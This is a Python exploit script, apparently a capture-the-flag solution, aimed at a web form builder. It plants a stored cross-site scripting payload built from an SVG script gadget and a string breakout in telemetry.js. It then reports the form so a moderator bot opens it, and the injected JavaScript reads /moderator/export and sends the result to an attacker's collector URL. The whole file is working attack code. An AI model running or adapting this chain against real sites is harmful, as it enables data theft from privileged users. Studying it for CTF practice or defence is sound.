#!/usr/bin/env python3
import sys, json, urllib.parse, urllib.request


def main():
    if len(sys.argv) < 3:
        print("usage: python3 exploit.py <TARGET_ORIGIN> <COLLECTOR_URL>")
        print("  e.g. python3 exploit.py http://136.71.2.216:6011 https://xxxx.webhook.site")
        sys.exit(1)

    target = sys.argv[1].rstrip('/')
    collector = sys.argv[2].rstrip('/')

    breakout_js = (
        "fetch('/moderator/export')"
        ".then(function(r){return r.text()})"
        ".then(function(f){top.location.href='" + collector + "/?f='+encodeURIComponent(f)})"
        ".catch(function(e){top.location.href='" + collector + "/?err='+encodeURIComponent(e.message)})"
    )

    page_param = '\\";' + breakout_js + '//'
    gadget_src = '/static/js/telemetry.js?page=' + urllib.parse.quote(page_param, safe='')
    svg_gadget = '<script href="' + gadget_src + '"></scr' + 'ipt>'
    payload = ('<select><selectedcontent></selectedcontent><option>'
               '<svg><g>' + svg_gadget + '</g></svg>'
               '</option></select>')
    markup = '<style></style>' + payload

    # 1) create the form
    body = ('markup=' + urllib.parse.quote(markup, safe='')).encode()
    req = urllib.request.Request(target + '/api/forms', data=body,
        headers={'content-type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(req, timeout=15) as r:
        j = json.load(r)
    fid = j['id']; furl = j['url']
    print('[+] form id =', fid, ' url =', furl)

    # 2) report it to the moderation queue
    req2 = urllib.request.Request(target + furl + '/report', data=b'', method='POST')
    with urllib.request.urlopen(req2, timeout=15) as r2:
        print('[+] report ->', r2.read().decode())

    print('[*] preview:', target + furl)
    print('[*] now watch your collector:', collector, 'for /?f=flag{...}')
    print('[*] (if nothing arrives, the live preview js is sweeping the iframe = handout behavior)')


if __name__ == '__main__':
    main()
    